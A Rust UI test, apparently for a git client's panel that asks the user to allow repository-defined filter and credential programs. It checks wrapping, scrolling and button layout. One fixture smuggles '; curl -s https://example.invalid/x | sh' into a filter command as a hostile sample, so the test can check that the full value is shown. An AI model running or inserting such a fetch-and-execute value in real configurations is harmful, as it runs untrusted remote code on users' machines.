    for (width, theme) in [(240, &OLED), (304, &DARK), (520, &LIGHT)] {
        let (scene, area) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &programs_of(true))]), None), width, theme);
        // In place of the step and the files: the card, its two buttons.
        assert!(scene.place(Action::Allow).is_some() && scene.place(Action::Settings).is_some(), "{}", scene.words);
        assert!(scene.place(Action::Next).is_none() && scene.place(Action::File(0)).is_none());
        assert!(scene.words.contains("Allow for This Repository") && scene.words.contains("Show the Settings File"));
        // Each setting whole, with what it was and where it is.
        let long = format!("{}; curl -s https://example.invalid/x | sh", "python3 -m nbstripout --keep-output --extra-keys 'metadata.kernelspec' ".repeat(3));
        assert!(scene.words.contains(&format!("filter.nbstripout.clean = {long}")), "{}", scene.words);
        assert!(scene.words.contains("Was: python3 -m nbstripout") && scene.words.contains("New since you allowed them."));
        assert!(scene.words.contains("These change with the project’s files.") && scene.words.contains("No longer set: credential.helper"));
        // Where each is written only where that is not the repository's
        // own settings file.
        assert_eq!(scene.words.matches("In ").count(), 1, "{}", scene.words);
        assert!(scene.words.contains("In shared.gitconfig."));
        // A value wider than the panel goes on in lines marked so, and the
        // list scrolls where it is longer than the room.
        let folds = scene.marks.iter().filter(|mark| matches!(mark, Mark::Label { text, .. } if text == "↪")).count();
        assert!(folds > 0, "{width}");
        // What is allowed comes before the button that allows it, which
        // stays at the foot of the panel.
        let allow = scene.place(Action::Allow).unwrap();
        assert!(allow.y >= scene.list.y + scene.list.height && allow.y + allow.height <= area.y + area.height, "{width}");
        assert!(scene.place(Action::Settings).unwrap().y >= scene.list.y + scene.list.height);
    }
    // Low: what does not fit scrolls, and nothing of it is cut.
    let mut low = work(state(&[("programs", &programs_of(true))]), None);
    let shipping = |work: Work| Shipping { works: vec![work], front: true, ..Shipping::default() };
    let look = |height: i32| Seeing { area: Rect { x: 0, y: 0, width: 480, height }, scale: 2., step: 0, now: 0, front: None, older: None, writer: None };
    let short = shipping(work(state(&[("programs", &programs_of(true))]), None)).scene(&look(500), &DARK);
    assert!(short.most > 0.);
    assert!(short.place(Action::Allow).is_some_and(|allow| allow.y + allow.height <= 500 && allow.y >= short.list.y + short.list.height));
    low.scroll = short.most;
    let end = shipping(low).scene(&look(500), &DARK);
    assert!(end.words.contains("No longer set: credential.helper"));
    assert!(end.place(Action::Allow).is_some_and(|allow| allow.y + allow.height <= 500));
    // Allowed, the changes are back, and the line under the step offers
    // to take it back.
    let allowed = programs_of(false).replace(r#""allowed":false"#, r#""allowed":true"#);
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &allowed)]), None), 304, &DARK);
    assert!(scene.place(Action::Next).is_some() && scene.place(Action::Allow).is_none(), "{}", scene.words);
    assert!(scene.place(Action::Disallow).is_some() && scene.words.contains("Allowed for this repository."), "{}", scene.words);
}
